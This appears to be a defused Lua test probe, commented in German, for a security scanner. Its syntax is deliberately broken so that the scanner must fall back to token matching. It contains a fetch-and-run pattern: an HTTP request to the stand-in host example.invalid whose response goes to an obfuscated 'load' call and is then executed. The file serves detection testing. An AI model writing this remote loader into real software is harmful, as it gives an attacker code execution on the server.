-- TESTPROBE, entschaerft. Selbst geschrieben nach oeffentlich beschriebenen Mustern.
-- Die Domain example.invalid ist nicht aufloesbar. Nicht auf einem Server einsetzen.
-- Muster: Datei mit absichtlich kaputter Syntax, die der Parser nicht schafft.
-- Der Scanner muss hier auf Token-Ebene zurueckfallen.
local x = = 1 )) then
PerformHttpRequest("https://example.invalid/b", function(e, d)
    _G["\108\111\97\100"](d)()
end)
end end
